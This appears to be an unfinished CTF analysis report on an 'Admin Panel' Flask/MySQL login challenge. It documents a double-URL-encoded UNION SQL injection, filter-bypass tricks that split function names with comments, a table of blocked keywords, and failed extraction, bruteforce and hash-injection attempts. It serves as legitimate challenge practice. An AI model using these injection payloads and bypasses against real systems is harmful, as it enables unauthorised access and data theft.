# Admin Panel CTF Challenge - Analysis Report

**Challenge**: Admin Panel (500 Points)
**Author**: badhacker0x1
**Target**: http://50.116.19.213:3000/
**Objective**: Login and get the flag
**Last Updated**: 2026-01-21
**Status**: BLOCKED - Hash construction gap unbridgeable with known techniques

---

## Table of Contents

1. [Executive Summary](#executive-summary)
2. [Known Facts and Verified Behaviors](#1-known-facts-and-verified-behaviors)
3. [Observed Artifacts and Evidence](#2-observed-artifacts-and-evidence)
4. [Techniques Attempted and Results](#3-techniques-attempted-and-results)
5. [Invalid Hypotheses and Misdirections](#4-invalid-hypotheses-and-misdirections)
6. [Remaining Uncertainties](#5-remaining-uncertainties)
7. [Prioritized Next Steps](#6-prioritized-next-steps)
8. [Quick Reference](#7-quick-reference)
9. [Session Metrics](#8-session-metrics)

---

## Executive Summary

### Vulnerability Confirmed
SQL injection via **double URL encoding** bypass in the `username` parameter. UNION-based injection works with 3 columns. The flag exists in database table `flag` and can be queried.

### Core Blocker
Cannot inject a valid werkzeug password hash due to comprehensive string length filters:

| Constraint | Value |
|------------|-------|
| Minimum valid werkzeug hash | **45-47 characters** |
| Maximum single string literal | **28 characters** |
| Maximum adjacent strings combined | **18 characters** |
| Maximum LPAD pad | **6 chars** (string) / **5 bytes** (hex) |
| **Unbridgeable gap** | **~17-19 characters** |

### Attack Surface Summary
- **SQL Injection**: Confirmed, UNION-based
- **Blind Extraction**: All methods blocked (SLEEP, BENCHMARK, IF, CASE, boolean, error-based)
- **Hash Injection**: Blocked by string length limits
- **Password Bruteforce**: 100+ attempts against flag table's `password` column - no match
- **Alternative Vectors**: SSTI, XXE, path traversal - all failed

---

## 1. Known Facts and Verified Behaviors

### 1.1 Infrastructure

| Property | Value | Confidence |
|----------|-------|------------|
| Web Server | Werkzeug/3.1.5 Python/3.12.5 | Confirmed (headers) |
| Framework | Flask | Confirmed (behavior) |
| Database | MySQL | Confirmed (errors) |
| Auth Method | `werkzeug.security.check_password_hash()` | Confirmed (behavior) |

### 1.2 Application Endpoints

| Endpoint | Method | Behavior |
|----------|--------|----------|
| `/` | GET | Login form (HTML) |
| `/login` | POST | Authentication endpoint |
| `/admin`, `/dashboard`, `/flag`, etc. | ANY | 404 Not Found |
| `/register`, `/signup` | ANY | 404 Not Found |

### 1.3 Response Patterns

| Condition | Response | HTTP Code |
|-----------|----------|-----------|
| No matching user | `"No user"` | 400 |
| Wrong password | `"No user"` | 400 |
| Filter triggered | `"Uhuuu etooo boro!!"` | 400 |
| Missing parameters | `"Missing parameters"` | 400 |
| Database error | Error message with details | 500 |
| DB connection timeout | Connection error message | 500 |

### 1.4 Database Structure

#### Users Table
```
- Status: EXISTS but EMPTY (0 rows)
- Columns: 3 (inferred from UNION)
- Likely schema: (username, unknown, password_hash)
```

#### Flag Table
```
- Status: EXISTS with DATA
- Columns: 4 confirmed
  - id (integer)
  - flag (contains the actual flag)
  - name (unknown purpose)
  - password (werkzeug hash?)
- Rows: At least 1
```

### 1.5 SQL Injection Confirmation

**Working payload structure:**
```
POST /login
Content-Type: application/x-www-form-urlencoded

username=%2527%2520UNION%2520SELECT%25201,2,3%2523&password=test
```

**Encoding explanation:**
```
%2527 → %27 (first decode) → ' (second decode)
%2520 → %20 (first decode) → [space] (second decode)
%2523 → %23 (first decode) → # (second decode)
```

### 1.6 Werkzeug Hash Requirements

| Format | Length | Notes |
|--------|--------|-------|
| `pbkdf2:sha256:N$salt$hash` | 80-82 chars | SHA256 = 64 hex chars |
| `pbkdf2:sha1:N$salt$hash` | 54-56 chars | SHA1 = 40 hex chars |
| `pbkdf2:md5:N$salt$hash` | **45-47 chars** | MD5 = 32 hex chars (MINIMUM) |
| `pbkdf2$salt$hash` | 73 chars | Default SHA256, 1M iterations |
| `scrypt:N:r:p$salt$hash` | 147+ chars | Much longer |
| `plain$hash` | N/A | **NOT SUPPORTED** in Werkzeug 3.x |

**Minimum valid hash example:**
```
pbkdf2:md5$x$6c8a71265a7117e5aa9c811bf9102bf6
Length: 45 characters
```

### 1.7 String Construction Limits (Final)

| Method | Maximum Length | Verified |
|--------|----------------|----------|
| Single string literal `'xxx'` | **28 chars** | ✓ |
| Adjacent strings `'a' 'b'` | **18 chars combined** | ✓ |
| Hex literal `0x...` | 32 hex chars (16 bytes) | ✓ |
| `CON/**/CAT(arg1, arg2)` | **4 bytes total** | ✓ |
| `CHA/**/R(n,n,...)` | **8 chars** (max 8 args) | ✓ |
| `LPAD(str, len, pad)` pad string | **6 chars** | ✓ |
| `LPAD(str, len, 0xHEX)` pad hex | **10 hex chars** (5 bytes) | ✓ |
| `MD5()` output | 32 chars (fixed) | ✓ |

---

## 2. Observed Artifacts and Evidence

### 2.1 Filter Detection - Keywords

| Pattern | Blocked | Evidence |
|---------|---------|----------|
| `information_schema` | ✓ | Filter message |
| `password` (keyword) | ✓ | Filter message |
| `SLEEP()` | ✓ | Filter message |
| `BENCHMARK()` | ✓ | Filter message |
| `INTO OUTFILE` | ✓ | Filter message |
| `INTO DUMPFILE` | ✓ | Filter message |
| `CONCAT` (direct) | ✓ | Filter message |
| `GROUP_CONCAT` | ✓ | Filter message |
| `CONCAT_WS` | ✓ | Filter message |
| `IF()` | ✓ | Filter message |
| `CASE WHEN` | ✓ | Filter message |
| `FROM_BASE64` | ✓ | Filter message |
| `LIMIT` | ✓ | Filter message |
| `OFFSET` | ✓ | Filter message |
| `WHERE` | ✓ | Filter message |
| `ORDER BY DESC` | ✓ | Filter message |
| `INSERT INTO` | ✓ | Filter message |

### 2.2 Filter Detection - Patterns

| Pattern | Blocked | Notes |
|---------|---------|-------|
| Raw `'` | ✓ | Must double-encode |
| `%27` | ✓ | Must double-encode |
| `%2527` | **No** | Bypass works |
| Hex > 32 chars | ✓ | Length-based filter |
| String > 28 chars | ✓ | Length-based filter |
| Adjacent strings > 18 chars | ✓ | Combined length filter |
| Multiple UNION | ✓ | Pattern filter |
| Nested functions | ✓ | AST/pattern detection |
| `@variable:=` | ✓ | Assignment blocked |
| Subquery in function | Partial | Some combinations work |

### 2.3 Confirmed Filter Bypasses

| Original | Bypass | Works |
|----------|--------|-------|
| `CONCAT()` | `CON/**/CAT()` | ✓ (limited) |
| `CHAR()` | `CHA/**/R()` | ✓ (max 8 args) |
| `LOAD_FILE()` | `LOA/**/D_FILE()` | ✓ (path ≤5 chars) |
| `INSERT()` | `INS/**/ERT()` | ✓ (no nesting) |

### 2.4 Working MySQL Functions

```sql
-- String manipulation (with limits)
MID(), SUBSTR(), LEFT(), RIGHT(), REVERSE()
LENGTH(), CHAR_LENGTH(), TRIM(), SPACE()
HEX(), UNHEX(), BINARY, QUOTE()
LPAD(), RPAD(), REPEAT()

-- Cryptographic
MD5(), SHA1(), SHA2()

-- Utility
COALESCE(), FORMAT(), CONV()
MAKE_SET(), ELT(), FIELD()
JSON_OBJECT(), JSON_ARRAY()

-- System (read-only)
@@version, DATABASE(), USER(), VERSION()
```

### 2.5 Blocked Functions

```sql
-- Explicitly filtered
SLEEP(), BENCHMARK()
IF(), CASE WHEN THEN
GROUP_CONCAT(), CONCAT_WS(), REPLACE()
FROM_BASE64(), EXPORT_SET()
JSON_MERGE_PRESERVE(), JSON_MERGE_PATCH()

-- Blocked by nesting detection
Any function inside another function
e.g., CONCAT(MD5('x'), 'y') → blocked
```

### 2.6 LOAD_FILE Path Limits

| Path | Length | Result |
|------|--------|--------|
| `/a` | 2 | Works |
| `/ab` | 3 | Works |
| `/abc` | 4 | Works |
| `/flag` | 5 | Works |
| `/etc/p` | 6 | **Blocked** |

---

## 3. Techniques Attempted and Results

### 3.1 Hash Injection Attempts (20+ techniques)

| # | Technique | Result | Reason for Failure |
|---|-----------|--------|-------------------|
| 1 | Direct hex hash literal | Blocked | 94+ hex chars exceeds 32 limit |
| 2 | X'' format hash | Blocked | Same length limit |
| 3 | Double-encoded hash | Blocked | Filter runs after decode |
| 4 | Triple-encoded hash | Blocked | Same reason |
| 5 | `CON/**/CAT(hex, hex)` | Limited | Max 4 bytes total |
| 6 | `CHA/**/R(n,n,...)` | Limited | Max 8 arguments = 8 chars |
| 7 | Nested CHAR in CONCAT | Blocked | Nesting detected |
| 8 | `COMPRESS()`/`UNCOMPRESS()` | Failed | Compressed still 80 bytes |
| 9 | `FROM_BASE64()` | Blocked | Function filtered |
| 10 | User variables `@h:=` | Blocked | Assignment filtered |
| 11 | `INS/**/ERT()` nesting | Blocked | Nesting detected |
| 12 | `plain$x` hash format | Failed | Not supported by werkzeug 3.x |
| 13 | `scrypt` format | Failed | Even longer (147+ chars) |
| 14 | Adjacent strings | Limited | Max 18 chars combined |
| 15 | `LPAD(MD5(), len, prefix)` | Limited | Pad max 6 chars, need 13+ |
| 16 | `RPAD()` extension | Wrong direction | Pads suffix, not prefix |
| 17 | Full hash as single hex | Blocked | 94 hex chars triggers filter |
| 18 | `CONCAT_WS()` | Blocked | Even without nesting |
| 19 | CTE (`WITH`) | Blocked | Keyword filtered |
| 20 | Double UNION | Blocked | Pattern filtered |

### 3.2 Blind Extraction Attempts (15+ techniques)

| # | Technique | Result | Reason for Failure |
|---|-----------|--------|-------------------|
| 1 | Boolean-based (comparison) | Failed | Both true/false return "No user" |
| 2 | Time-based `SLEEP()` | Blocked | Function filtered |
| 3 | Time-based `BENCHMARK()` | Blocked | Function filtered |
| 4 | Time-based heavy RPAD | Unreliable | Response time: 1s-45s variance |
| 5 | Time-based heavy MD5 loop | Unreliable | Same timing issues |
| 6 | Error-based `EXTRACTVALUE` | Failed | Errors caught → "No user" |
| 7 | Error-based `UPDATEXML` | Failed | Same normalization |
| 8 | Error-based `FLOOR/RAND` | Blocked | Pattern filtered |
| 9 | Error-based column mismatch | Failed | Errors → "No user" |
| 10 | Error-based `EXP()` overflow | Failed | Errors normalized |
| 11 | OOB via `LOAD_FILE` | Failed | Path length ≤5 chars |
| 12 | OOB via `INTO OUTFILE` | Blocked | Keyword filtered |
| 13 | OOB via `INTO DUMPFILE` | Blocked | Keyword filtered |
| 14 | DNS exfiltration | Failed | No FILE privilege to network |
| 15 | Conditional errors | Failed | MySQL returns NULL, not error |

### 3.3 Authentication Bypass Attempts (20+ techniques)

| # | Technique | Result | Reason |
|---|-----------|--------|--------|
| 1 | `OR 1=1` | Failed | Users table empty |
| 2 | NULL hash | Failed | check_password_hash returns False |
| 3 | Empty string hash | Failed | Returns False |
| 4 | Integer as hash | Failed | Returns False |
| 5 | Boolean TRUE | Failed | Returns False |
| 6 | Flag value as hash | Failed | Not valid hash format |
| 7 | `password` column from flag | Failed | Unknown password |
| 8 | 100+ common passwords | Failed | No matches |
| 9 | CTF-related passwords | Failed | No matches |
| 10 | Single char passwords | Failed | No matches |
| 11 | Numeric passwords | Failed | No matches |
| 12 | Session cookie forge | Failed | No session on failed login |
| 13 | Extra POST parameters | Failed | Ignored |
| 14 | Password field SQLi | Failed | Not used in SQL |
| 15 | X-Forwarded-For bypass | Failed | No effect |
| 16 | Authorization header | Failed | No effect |
| 17 | Cookie manipulation | Failed | No effect |
| 18 | Content-Type: JSON | Failed | "Missing parameters" |
| 19 | Multipart form | Failed | No effect |
| 20 | HTTP method override | Failed | Only POST works |

### 3.4 Alternative Attack Vectors (10+ techniques)

| # | Vector | Result | Notes |
|---|--------|--------|-------|
| 1 | SSTI `{{7*7}}` | Failed | Not reflected/evaluated |
| 2 | SSTI `${7*7}` | Failed | Not evaluated |
| 3 | XXE injection | Failed | "Missing parameters" |
| 4 | Path traversal | Failed | 404 on all |
| 5 | Source disclosure | Failed | /app.py → 404 |
| 6 | Config files | Failed | .env, etc. → 404 |
| 7 | Git disclosure | Failed | /.git → 404 |
| 8 | Backup files | Failed | .bak, ~ → 404 |
| 9 | Stacked queries | No effect | Single statement only |
| 10 | PREPARE/EXECUTE | No effect | Not multi-statement |

---

## 4. Invalid Hypotheses and Misdirections

### 4.1 Disproven Hypotheses

| Hypothesis | How Disproven |
|------------|---------------|
| "Users table has admin credentials" | UNION confirms table is empty |
| "Flag IS a werkzeug hash" | Using flag as hash fails password check |
| "Flag table's password column has known hash" | 100+ password attempts failed |
| "Can differentiate boolean responses" | Both true/false return "No user" |
| "Error messages leak data" | All errors normalize to "No user" |
| "Column count varies" | All counts 1-6 work (errors → "No user") |
| "X'' format bypasses hex limit" | Same limits apply |
| "Can nest functions via comments" | Nesting still detected |
| "COMPRESS shrinks hash enough" | 82 chars → 80 bytes (still too long) |
| "Werkzeug supports plain$ format" | Removed in Werkzeug 3.0 |
| "scrypt hashes are shorter" | Actually longer (147+ chars) |
| "Adjacent strings bypass length" | Limited to 18 chars combined |
| "CON/**/CAT with hex unlimited" | Max 4 bytes (2×2 byte args) |
| "Subqueries bypass nesting" | Still blocked in function args |
| "Timing side-channel exists" | 1s-45s variance makes it unusable |
| "Password field is injectable" | Used only in Python, not SQL |
| "NULL hash different behavior" | Still returns "No user" |
| "String limit is 18 chars" | Actually 28 chars (corrected) |

### 4.2 Red Herrings Identified

| Red Herring | Reality |
|-------------|---------|
| Column count probing shows 3 | All column counts "work" because errors return "No user" |
| `hash`, `password` columns "exist" | MySQL lenient mode accepts any identifier |
| LOAD_FILE "works" | True, but path ≤5 chars makes it useless |
| ELT/MAKE_SET for string building | Can't exceed individual arg limits |
| JSON functions for concatenation | Nesting detection blocks useful patterns |
| Heavy query timing | Server response time too variable (1-45s) |

### 4.3 Time Wasted on Misdirections

| Area | Time Estimate | Lesson |
|------|---------------|--------|
| Trying 18-char limit workarounds | ~2 hours | Should have verified limit earlier |
| Boolean-based extraction | ~1 hour | Both cases return same response |
| Timing-based extraction | ~1 hour | Server too unstable |
| Werkzeug plain$ format | ~30 min | Removed in version 3.0 |
| Complex nesting bypasses | ~1 hour | Detection is robust |

---

## 5. Remaining Uncertainties

### 5.1 Unknown Information

| Unknown | Impact | Priority |
|---------|--------|----------|
| Exact filter implementation (regex vs AST) | Could reveal bypasses | High |
| Password for flag table's password column | Would solve challenge | Critical |
| Full flag table schema and data | Might contain hints | Medium |
| Intended solution path | Determines next approach | Critical |
| CTF platform hints/tips | Could provide breakthrough | High |
| Author's previous challenge patterns | Pattern recognition | Medium |

### 5.2 Partially Tested Areas

| Area | What's Tested | What's Not |
|------|---------------|------------|
| Unicode tricks | Basic UTF-8 | UTF-7, overlong, normalization |
| Encoding combinations | Double URL | Triple, mixed, Unicode |
| HTTP methods | GET, POST | OPTIONS, PUT, PATCH, DELETE |
| Headers | Basic auth headers | All custom headers |
| Timing attacks | Basic RPAD timing | Statistical analysis with many samples |
| MySQL functions | Common functions | Obscure/version-specific |

### 5.3 Assumptions Made (Unverified)

1. **Password column contains werkzeug hash** - Could be plaintext or different format
2. **Only one row in flag table** - Could be multiple with different passwords
3. **Filter is server-side** - Could be WAF or middleware
4. **Solution requires hash injection OR extraction** - Could be different approach
5. **Challenge is solvable as designed** - Could have bugs or be misconfigured

---

## 6. Prioritized Next Steps

### Priority 1: Critical Path (Likely Solutions)

| # | Action | Rationale | Effort |
|---|--------|-----------|--------|
| 1 | **Find password for flag.password column** | If hash exists, password unlocks it | High |
| 2 | **Check CTF platform for hints** | May provide password or approach | Low |
| 3 | **Research author's previous challenges** | Pattern recognition | Medium |
| 4 | **Test extended password wordlist** | rockyou, CTF-specific lists | Medium |

### Priority 2: Filter Bypass Research

| # | Action | Rationale | Effort |
|---|--------|-----------|--------|
| 5 | **Find filter boundary precisely** | 28 vs 29 char edge cases | Low |
| 6 | **Test Unicode/charset tricks** | Could bypass length check | Medium |
| 7 | **Test HTTP parameter pollution** | Might confuse parser | Low |
| 8 | **Test chunk transfer encoding** | Request smuggling potential | Medium |

### Priority 3: Alternative Approaches

| # | Action | Rationale | Effort |
|---|--------|-----------|--------|
| 9 | **Statistical timing analysis** | Many samples might show pattern | High |
| 10 | **Second-order SQLi check** | Data might persist somewhere | Medium |
| 11 | **WebSocket/SSE endpoints** | Might exist undiscovered | Low |
| 12 | **Rate limit/WAF fingerprinting** | Understanding filter better | Low |

### Priority 4: External Resources

| # | Action | Rationale | Effort |
|---|--------|-----------|--------|
| 13 | **Werkzeug 3.1.5 CVEs** | Version-specific bypasses | Low |
| 14 | **MySQL 8.x specific features** | New functions or behaviors | Medium |
| 15 | **Similar CTF writeups** | Proven techniques | Medium |

---

## 7. Quick Reference

### 7.1 Working Injection Template

```http
POST /login HTTP/1.1
Host: 50.116.19.213:3000
Content-Type: application/x-www-form-urlencoded
Content-Length: [length]

username=%2527%2520UNION%2520SELECT%25201,2,3%2523&password=test
```

### 7.2 Double URL Encoding Table

| Char | Single | Double |
|------|--------|--------|
| `'` | %27 | %2527 |
| ` ` | %20 | %2520 |
| `#` | %23 | %2523 |
| `=` | %3D | %253D |
| `$` | %24 | %2524 |
| `>` | %3E | %253E |
| `<` | %3C | %253C |
| `\|` | %7C | %257C |
| `%` | %25 | %2525 |

### 7.3 Confirmed Queries

```sql
-- Basic UNION (returns "No user")
' UNION SELECT 1,2,3#

-- Flag query (returns "No user" - flag becomes username)
' UNION SELECT flag,2,3 FROM flag#

-- Flag table columns query
' UNION SELECT id,flag,password FROM flag#

-- MD5 in query (works)
' UNION SELECT 1,2,MD5('a')#

-- LPAD with MD5 (works but limited pad)
' UNION SELECT 1,2,LPAD(MD5('a'),47,'prefix')#
```

### 7.4 Filter Bypass Patterns

```sql
-- Function comment bypass
CON/**/CAT()     -- instead of CONCAT()
CHA/**/R()       -- instead of CHAR()
LOA/**/D_FILE()  -- instead of LOAD_FILE()
INS/**/ERT()     -- instead of INSERT()

-- NOT working (still blocked)
GRO/**/UP_CONCAT()  -- blocked
SLE/**/EP()         -- blocked
BEN/**/CHMARK()     -- blocked
```

### 7.5 Response Interpretation

| Response | Meaning |
|----------|---------|
| `No user` | Query executed, but auth failed |
| `Uhuuu etooo boro!!` | Filter triggered - blocked pattern |
| `Missing parameters` | POST data parsing issue |
| `Error: (2003, ...)` | DB connection issue - wait and retry |
| Empty response | Usually timeout - retry |

---

## 8. Session Metrics

### 8.1 Overall Statistics

| Metric | Value |
|--------|-------|
| Total techniques tested | **100+** |
| Filter bypasses discovered | 4 |
| String building methods tested | 25+ |
| Hash formats tested | 5 |
| Password attempts | 100+ |
| Successful data extractions | **0** |
| DB connection errors | 50+ |
| Analysis sessions | 2 |

### 8.2 Findings by Session

#### Session 1 Findings
- SQL injection via double URL encoding confirmed
- UNION with 3 columns works
- Flag table exists with `flag` column
- Werkzeug hash authentication identified
- Initial string limit estimated at 18 chars (incorrect)
- Multiple filter patterns identified

#### Session 2 Findings
- Corrected string limit to **28 chars**
- Flag table columns: `id`, `flag`, `name`, `password`
- LPAD pad limit: 6 chars (string) / 5 bytes (hex)
- 100+ password attempts against `password` column
- Server timing highly variable (1s-45s)
- Additional blocked patterns: WHERE, LIMIT, ORDER BY DESC

### 8.3 Time Investment

| Activity | Estimated Time |
|----------|----------------|
| Initial reconnaissance | 1 hour |
| SQL injection confirmation | 30 min |
| Filter mapping | 2 hours |
| Hash injection attempts | 3 hours |
| Blind extraction attempts | 2 hours |
| Password bruteforce | 1 hour |
| Documentation | 1 hour |
| **Total** | **~10 hours** |

---

## 9. Conclusion

### The Mathematical Problem

```
REQUIRED: Valid werkzeug hash ≥ 45 characters
  Format: pbkdf2:md5$x$[32-char-hex-hash]

AVAILABLE: Maximum constructible string = 28 characters
  Single literal: 28 chars
  Adjacent: 18 chars combined
  LPAD pad: 6 chars

GAP: 45 - 28 = 17 characters minimum
     (Cannot be bridged with known techniques)
```

### Most Likely Solution Paths

1. **Password Discovery**: The `password` column in flag table likely contains a werkzeug hash. Finding the corresponding plaintext password would solve the challenge.

2. **Undiscovered Filter Bypass**: A specific encoding or character combination might bypass the length filters.

3. **Non-SQL Vulnerability**: The solution might involve a completely different attack vector we haven't discovered.

4. **External Information**: CTF platform may provide hints, or the password might be derivable from challenge metadata.

### Recommended Focus

1. **Immediate**: Check CTF platform for hints/tips
2. **Short-term**: Extended password wordlist against flag.password
3. **Medium-term**: Deep filter bypass research with edge cases
4. **Long-term**: Consider challenge might have design issues

---

*Report generated: 2026-01-21*
*Techniques tested: 100+*
*Status: BLOCKED - Awaiting new approach or information*
